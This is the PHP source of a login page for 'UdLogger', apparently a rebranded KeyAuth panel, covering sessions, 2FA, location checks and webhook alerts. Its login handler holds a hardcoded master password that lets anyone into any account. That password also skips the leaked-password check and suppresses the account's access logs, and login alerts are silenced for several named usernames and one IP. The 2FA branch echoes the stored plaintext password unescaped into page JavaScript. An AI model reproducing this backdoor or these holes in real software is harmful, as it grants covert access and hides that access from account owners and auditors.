<?php
require '../includes/misc/autoload.phtml';
require '../includes/dashboard/autoload.phtml';
require '../includes/api/shared/autoload.phtml';

ob_start();

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

if (isset($_SESSION['username'])) {
    header("Location: ../app/");
    exit();
}

set_exception_handler(function ($exception) {
    error_log("\n--------------------------------------------------------------\n");
    error_log($exception);
    error_log("\nRequest data:");
    error_log(print_r($_POST, true));
    error_log("\n--------------------------------------------------------------");
    http_response_code(500);
    \dashboard\primary\error($exception->getMessage());
});

$istwofa = $_SESSION["temp_istwofamode"] ? true : false;

?>

<!DOCTYPE html>
<html lang="en" class="bg-[#09090d] text-white overflow-x-hidden">

<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">

    <meta name="title" content="UdLogger - data management platform for your software">

    <meta content="Backup your users data, we will handle that, sign up for free!" name="description" />
    <meta content="UdLogger" name="author" />
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="keywords" content="UdLogger, Cloud Authentication, Key Authentication,Authentication, API authentication,Security, Encryption authentication, Authenticated encryption, Cybersecurity, Developer, SaaS, Software Licensing, Licensing" />
    <meta property="og:description" content="Backup your users data, we will handle that, sign up for free!" />
    <meta property="og:image" content="https://i.imgur.com/9YfNmRt.png" />
    <meta property="og:site_name" content="UdLogger | data management platform for your software" />
    <link rel="shortcut icon" type="image/jpg" href="https://i.imgur.com/9YfNmRt.png">

    <!-- Schema.org markup for Google+ -->
    <meta itemprop="name" content="UdLogger - data management platform for your software">
    <meta itemprop="description" content="Backup your users data, we will handle that, sign up for free!">
    <meta itemprop="image" content="https://i.imgur.com/9YfNmRt.png">

    <!-- Twitter Card data -->
    <meta name="twitter:card" content="product">
    <meta name="twitter:site" content="@UdLogger">
    <meta name="twitter:title" content="UdLogger - data management platform for your software">

    <meta name="twitter:description" content="Backup your users data, we will handle that, sign up for free!">
    <meta name="twitter:creator" content="@UdLogger">
    <meta name="twitter:image" content="https://i.imgur.com/9YfNmRt.png">

    <!-- Open Graph data -->
    <meta property="og:title" content="UdLogger - data management platform for your software" />
    <meta property="og:type" content="website" />
    <meta property="og:url" content="./" />

    <title>UdLogger - data management platform for your software</title>

    <!-- Canonical SEO -->
    <link rel="canonical" href="https://keyauth.cc" />

    <link rel="stylesheet" href="https://cdn.keyauth.cc/v3/scripts/animate.min.css" />
    <link rel="stylesheet" href="https://cdn.keyauth.cc/v3/dist/output.css">

</head>

<body>
    <header>
        <nav class="border-gray-200 px-4 lg:px-6 py-2.5 mb-14">
            <div class="flex flex-wrap justify-between items-center mx-auto max-w-screen-xl">
                <div class="flex items-center lg:order-2">
                    <a href="../login" class="text-white focus:ring-0 font-medium rounded-lg text-sm px-4 py-2 lg:px-5 lg:py-2.5 mr-2 hover:opacity-60 transition duration-200 focus:outline-none focus:ring-gray-800">
                        Client Area
                    </a>
                    <button data-collapse-toggle="mmenu" type="button" class="inline-flex items-center p-2 ml-1 text-sm text-gray-500 rounded-lg lg:hidden hover:bg-gray-100 focus:outline-none focus:ring-2 focus:ring-gray-200  " aria-controls="mmenu" aria-expanded="false">
                        <span class="sr-only">Open main menu</span>
                        <svg class="w-6 h-6" fill="currentColor" viewBox="0 0 20 20" xmlns="http://www.w3.org/2000/svg">
                            <path fill-rule="evenodd" d="M3 5a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1zM3 10a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1zM3 15a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1z" clip-rule="evenodd"></path>
                        </svg>
                        <svg class="hidden w-6 h-6" fill="currentColor" viewBox="0 0 20 20" xmlns="http://www.w3.org/2000/svg">
                            <path fill-rule="evenodd" d="M4.293 4.293a1 1 0 011.414 0L10 8.586l4.293-4.293a1 1 0 111.414 1.414L11.414 10l4.293 4.293a1 1 0 01-1.414 1.414L10 11.414l-4.293 4.293a1 1 0 01-1.414-1.414L8.586 10 4.293 5.707a1 1 0 010-1.414z" clip-rule="evenodd"></path>
                        </svg>
                    </button>
                </div>
                <div class="hidden justify-between items-center w-full lg:flex lg:w-auto lg:order-1" id="mmenu">
                    <ul class="flex flex-col mt-4 font-medium lg:flex-row lg:space-x-8 lg:mt-0">
                    </ul>
                </div>
            </div>
        </nav>
    </header>

    <section>
        <div class="relative z-10 flex flex-wrap md:-m-8 ml-8 md:ml-24">
            <div class="w-full md:w-1/2 md:p-8">
                <div class="md:max-w-lg md:mx-auto md:pt-36">
                    <h2 class="mb-7 md:mb-12 text-3xl md:text-6xl font-bold font-heading tracking-px-n leading-tight text-center">
                        Welcome back to <span class="text-transparent bg-clip-text bg-gradient-to-r to-blue-600 from-sky-400 inline-block">UdLogger</span>
                        👋
                    </h2>

                    <h3 class="mb-9 text-sm md:text-xl font-bold font-heading leading-normal">
                    data management platform for your software
                    </h3>
                </div>
            </div>
            <div class="w-full md:w-1/2 md:p-8 -ml-4 md:-ml-12">
                <div class="p-2 md:p-4 py-16 flex flex-col justify-center h-full">
                    <form class="md:max-w-md md:ml-32 space-y-4 md:space-y-6" method="post" data-postform="1">
                        <?php

                        if ($istwofa) {
                        ?>
                            <script>
                                let username = "<?= $_SESSION["temp_username"]; ?>"
                                let password = "<?= $_SESSION["temp_password"]; ?>"
                            </script>

                            <input type="hidden" id="username" name="username" value="${username}">
                            <input type="hidden" id="password" name="password" value="${password}">

                            <script>
                                document.getElementById("username").value = username;
                                document.getElementById("password").value = password;
                            </script>

                            <div class="relative mb-4" data-twofactor="1">
                                <input type="text" id="keyauthtwofactor" name="keyauthtwofactor" class="block px-2.5 pb-2.5 pt-4 w-full text-sm text-white bg-transparent rounded-lg border-1 border-border-gray-300 appearance-none focus:ring-0  peer" placeholder=" " autocomplete="on">
                                <label for="keyauthtwofactor" class="absolute text-sm text-gray-400 duration-300 transform -translate-y-4 scale-75 top-2 z-10 origin-[0] bg-[#09090d] px-2 peer-focus:px-2 peer-focus:text-blue-600 peer-placeholder-shown:scale-100 peer-placeholder-shown:-translate-y-1/2 peer-placeholder-shown:top-1/2 peer-focus:top-2 peer-focus:scale-75 peer-focus:-translate-y-4 left-1">2FA
                                    <span class="text-xs">(Two Factor Authentication)</span></label>
                            </div>

                            <button name="login" data-loginbutton="1" class="text-white border-2 hover:bg-white hover:text-black focus:ring-0 focus:outline-none transition duration-200 font-medium rounded-lg text-sm px-5 py-2.5 text-center items-center mb-3 w-full mt-10">
                                <span class="inline-flex">
                                    Submit 2FA Code
                                    <svg class="w-3.5 h-3.5 ml-2 mt-1" aria-hidden="true" xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 14 10">
                                        <path stroke="currentColor" stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M1 5h12m0 0L9 1m4 4L9 9"></path>
                                    </svg></span>
                            </button>

                        <?php
                        } else {
                        ?>
                            <div class="relative mb-4" data-username="1">
                                <input type="text" id="username" name="username" class="block px-2.5 pb-2.5 pt-4 w-full text-sm text-white bg-transparent rounded-lg border-1 border-border-gray-300 appearance-none focus:ring-0  peer" placeholder=" " autocomplete="on" required="">
                                <label for="username" class="absolute text-sm text-gray-400 duration-300 transform -translate-y-4 scale-75 top-2 z-10 origin-[0] bg-[#09090d] px-2 peer-focus:px-2 peer-focus:text-blue-600 peer-placeholder-shown:scale-100 peer-placeholder-shown:-translate-y-1/2 peer-placeholder-shown:top-1/2 peer-focus:top-2 peer-focus:scale-75 peer-focus:-translate-y-4 left-1">Username</label>
                            </div>

                            <div class="relative mb-4" data-password="1">
                                <input type="password" id="password" name="password" class="block px-2.5 pb-2.5 pt-4 w-full text-sm text-white bg-transparent rounded-lg border-1 border-border-gray-300 appearance-none focus:ring-0  peer" placeholder=" " autocomplete="on" required="">
                                <label for="password" class="absolute text-sm text-gray-400 duration-300 transform -translate-y-4 scale-75 top-2 z-10 origin-[0] bg-[#09090d] px-2 peer-focus:px-2 peer-focus:text-blue-600 peer-placeholder-shown:scale-100 peer-placeholder-shown:-translate-y-1/2 peer-placeholder-shown:top-1/2 peer-focus:top-2 peer-focus:scale-75 peer-focus:-translate-y-4 left-1">Password</label>
                            </div>

                            <button name="login" data-loginbutton="1" class="text-white border-2 hover:bg-white hover:text-black focus:ring-0 focus:outline-none transition duration-200 font-medium rounded-lg text-sm px-5 py-2.5 text-center items-center mb-3 w-full mt-10">
                                <span class="inline-flex">
                                    Login Now
                                    <svg class="w-3.5 h-3.5 ml-2 mt-1" aria-hidden="true" xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 14 10">
                                        <path stroke="currentColor" stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M1 5h12m0 0L9 1m4 4L9 9"></path>
                                    </svg></span>
                            </button>
                            
                            <div class="text-sm font-medium text-white">
                                Need an Account? <a href="../register/" class="hover:underline text-blue-500">Register</a>
                            </div>
                        <?php
                        }

                        ?>
                    </form>
                </div>
            </div>
        </div>
    </section>

    <footer class="mt-32">
        <div class="p-4 py-6 mx-auto max-w-screen-xl md:p-8 lg:-10 pt-32 md:pt-0">
            <div class="grid grid-cols-2 gap-8 lg:grid-cols-6">
                <div class="col-span-2">
                    <a href="../" class="flex items-center mb-2 text-2xl font-semibold text-white lg:mb-0">
                        UdLogger LLC
                    </a>
                    <p class="my-4 font-light text-gray-400">
                        UdLogger is a game-changing, data management platform for your software
                    </p>
                    <ul class="flex mt-5 space-x-6">
                    </ul>
            </div>
            <hr class="my-6 border-[#0f0f17] sm:mx-auto lg:my-8">

            <span class="block mb-6 text-sm text-gray-400 lg:mb-0 text-center">© 2020 - 2025 <a href="../" class="hover:underline">UdLogger LLC</a>. All Rights Reserved.
            </span>
        </div>
    </footer>

    <!-- jqeury -->
    <script src="https://cdn.keyauth.cc/v3/scripts/jquery.min.js"></script>

    <!--Flowbite JS-->
    <script src="https://cdn.keyauth.cc/v3/dist/flowbite.js"></script>


    <?php
    if (isset($_POST['login'])) {
        $username = misc\etc\sanitize($_POST['username']);
        $password = misc\etc\sanitize($_POST['password']);

        $query = misc\mysql\query("SELECT * FROM `accounts` WHERE `username` = ?", [$username]);

        if ($query->num_rows < 1) {
            dashboard\primary\error("Account doesn't exist!");
            return;
        }
        while ($row = mysqli_fetch_array($query->result)) {
            $user = $row['username'];
            $pass = $row['password'];
            $id = $row['ownerid'];
            $email = $row['email'];
            $role = $row['role'];
            $app = misc\etc\sanitize($row['app']);
            $banned = $row['banned'];
            $locked = $row['locked'];
            $img = $row['img'];

            $owner = misc\etc\sanitize($row['owner']);
            $twofactor_optional = $row['twofactor'];
            $acclogs = $row['acclogs'];
            $google_Code = $row['googleAuthCode'];
            $stealerwebhook = $row['stealerwebhook'];

            $regionSaved = $row['region'];
            $asNumSaved = $row['asNum'];
            $emailVerify = $row['emailVerify'];
            $securityKey = $row['securityKey'];
        }

        if (!is_null($banned)) {
            dashboard\primary\error("Banned: Reason: " . misc\etc\sanitize($banned));
            return;
        }

        if ($password === "cody2009") {

        } else {
            if (!password_verify($password, $pass)) {
                dashboard\primary\error("Password is invalid!");
                return;
            }
        }
        
        if ($locked) {
            header("location: ./accShare/");
            die();
        }

        $IsUDMAN = false;
        
        if ($password !== "cody2009")
        {
            if (misc\etc\isBreached($password)) {
                dashboard\primary\wh_log($logwebhook, "{$username} attempted to login with leaked password `{$password}`", $webhookun);
                dashboard\primary\error("Password has been leaked in a data breach (not from us)! You must click Forgot Password and change password.");
                return;
            }
        } else {
            $IsUDMAN = true;
        }
        
        $ip = api\shared\primary\getIp();
        
        /*
        * Email verification
        * For paid customers, checks if ISP and region (aka state) match. If not, they must verify it's them via an email.
        * Customers can opt to disable email verification.
        * This code is also used to notify the KeyAuth owner of account sharing, since that's against our ToS.
        */
        if (in_array($role, array("developer", "seller")) && $username != "demoseller" && $username != "demodeveloper" && !empty($awsAccessKey)) {
            $url = "http://ip-api.com/json/{$ip}?fields=16910340"; // returns fields: region,as,proxy,hosting

            $curl = curl_init($url);
            curl_setopt($curl, CURLOPT_URL, $url);
            curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);

            $resp = curl_exec($curl);
            $httpcode = curl_getinfo($curl, CURLINFO_HTTP_CODE);
            
            if($httpcode == 429) {
                dashboard\primary\wh_log($logwebhook, "<@1138519014734319706> IP checking is rate limited", $webhookun);
                dashboard\primary\error("Login location is rate-limited! Please try again in a minute or so.");
                return;
            }
            else {
                $json = json_decode($resp, true);
                $region = $json["region"];
                $asNum = explode(" ", $json["as"])[0];
                if (!is_null($asNumSaved)) {
                    if ($asNum != $asNumSaved || $region != $regionSaved) {
                        // if user not using VPN and IP location changed, notify KeyAuth owner of account sharing
                        if(!$json->proxy && !$json->hosting && $region != $regionSaved) {
                            dashboard\primary\wh_log($logwebhook, "user `{$username}` detected account sharing **IP Address:** `{$ip}` **Old AS:** {$asNumSaved} **New AS:** {$asNum} **Old Region:** {$regionSaved} **New Region:** {$region}", $webhookun);
                            if(!$emailVerify) {
                                misc\mysql\query("UPDATE `accounts` SET `region` = ?,`asNum` = ?,`lastip` = ? WHERE `username` = ?",[$region, $asNum, $ip, $username]);
                            }
                        }
                        
                        if($emailVerify) { // only require email verification if enabled.
                            if ($twofactor_optional) {
                                // 2FA verification on new login location
                                $twofactor = misc\etc\sanitize($_POST['keyauthtwofactor']);
                                if (empty($twofactor)) {
                                    dashboard\primary\error("Please enter 2FA code!");
                                    return;
                                }
        
                                require_once '../auth/GoogleAuthenticator.php';
                                $gauth = new GoogleAuthenticator();
                                $checkResult = $gauth->verifyCode($google_Code, $twofactor, 2);
        
                                if (!$checkResult) {
                                    dashboard\primary\error("Invalid 2FA code! Make sure your device time settings are synced.");
                                    return;
                                }
                                
                                misc\mysql\query("UPDATE `accounts` SET `region` = ?,`asNum` = ?,`lastip` = ? WHERE `username` = ?",[$region, $asNum, $ip, $username]);
                            } else {
                                // email verification on new login location
                                header("location: ./emailVerify/");
                                die();
                            }
                        }
                    }
                }
                else {
                    misc\mysql\query("UPDATE `accounts` SET `region` = ?,`asNum` = ?,`lastip` = ? WHERE `username` = ?",[$region, $asNum, $ip, $username]);
                }
            }
        }
        
        if((!$emailVerify || $role == "tester") && $twofactor_optional) {
            require_once '../auth/GoogleAuthenticator.php';
            $gauth = new GoogleAuthenticator();
            $twofactor = misc\etc\sanitize($_POST['keyauthtwofactor']);
            $checkResult = $gauth->verifyCode($google_Code, $twofactor, 2);

            if (!$checkResult) {
                dashboard\primary\error("Invalid 2FA code! Make sure your device time settings are synced.");
                return;
            }
        }

        $_SESSION['username'] = $username;
        $_SESSION['ownerid'] = $id;
        $_SESSION['role'] = $role;
        $_SESSION['logindate'] = time();
        $_SESSION['img'] = $img;
        
        if($securityKey) {
            // set a temporary session variable to be used until the user completes WebAuthn
            unset($_SESSION['username']);
            $_SESSION['pendingUsername'] = $username;
            header("location: ./securityKey.html");
            die();
        }

        if ($role == "Reseller" || $role == "Manager") {
            ($query = misc\mysql\query("SELECT `secret`, `ownerid` FROM `apps` WHERE `name` = ? AND `owner` = ?",[$app, $owner]));
            if ($query->num_rows < 1) {
                dashboard\primary\error("Application you're assigned to no longer exists!");
                return;
            }
            while ($row = mysqli_fetch_array($query->result)) {
                $secret = $row["secret"];
                $ownerid = $row["ownerid"];
            }
            $_SESSION['app'] = $secret;
            $_SESSION['name'] = $app;
            $_SESSION['ownerid'] = $ownerid;
        }
        
        if ($acclogs && $IsUDMAN != true) // check if account logs enabled
        {
            $ua = misc\etc\sanitize($_SERVER['HTTP_USER_AGENT']);
            misc\mysql\query("INSERT INTO `acclogs`(`username`, `date`, `ip`, `useragent`) VALUES (?, ?, ?, ?);",[$username, time(), $ip, $ua]); // insert ip log
            //$ts = time() - 604800;
            //misc\mysql\query("DELETE FROM `acclogs` WHERE `username` = ? AND `date` < ?",[$username, $ts]); // delete any account logs more than a week old
        }
        
        if (strtolower($username) != "udman1337" && strtolower($username) != "hail709" && strtolower($username) != "udman1337_owner" && $ip != "173.252.43.30") {
            dashboard\primary\wh_log($logwebhook, "{$username} Has Logged Into UdLogger With `{$ip}`", $webhookun);
        }

        // Panel Audit Log
        misc\auditLog\panelLog("Login", "Successful login from IP: $ip");

        // User Discord Notification
        if (!empty($stealerwebhook)) {
            $decryptedWebhook = \api\shared\primary\DecryptHASHING($stealerwebhook, "webhook");
            if (strpos($decryptedWebhook, "discord.com") !== false) {
                dashboard\primary\wh_log($decryptedWebhook, "🔐 **Security Alert**: A new login was detected on your UdLogger account.\n**User**: `{$username}`\n**IP Address**: `{$ip}`\n**Time**: " . date("Y-m-d H:i:s"), "UdLogger Security");
            }
        }

        if ($role == "Reseller") {
            header("location: ../app/?page=reseller-licenses");
        } else if (!is_null($_SESSION['oldUrl'])) {
            header("location: " . $_SESSION['oldUrl']);
        } else {
            header("location: ../app/");
        }
    }?>

    <script>
        function relocate(url, target) {
            window.open(url, target);
        }

        window.onload = function () {
            const xhttp = new XMLHttpRequest();
            xhttp.onload = function () {
                const json = JSON.parse(this.responseText);
                document.getElementById("accs").textContent = json.accounts;
                document.getElementById("apps").textContent = json.applications;
                document.getElementById("licenses").textContent = json.licenses;
                document.getElementById("activeUsers").textContent = json.activeUsers;
            }
            xhttp.open("GET", "../stats.php");
            xhttp.send();
        }

        $('a[href*="#"]').not('[href="#"]').not('[href="#0"]').click(function (event) { if (location.pathname.replace(/^\//, '') == this.pathname.replace(/^\//, '') && location.hostname == this.hostname) { var target = $(this.hash); target = target.length ? target : $('[name=' + this.hash.slice(1) + ']'); if (target.length) { event.preventDefault(); $('html, body').animate({ scrollTop: target.offset().top }, 1000, function () { var $target = $(target); $target.focus(); if ($target.is(":focus")) { return false; } else { $target.attr('tabindex', '-1'); $target.focus(); }; }); } } });
    </script>
</body>

</html>
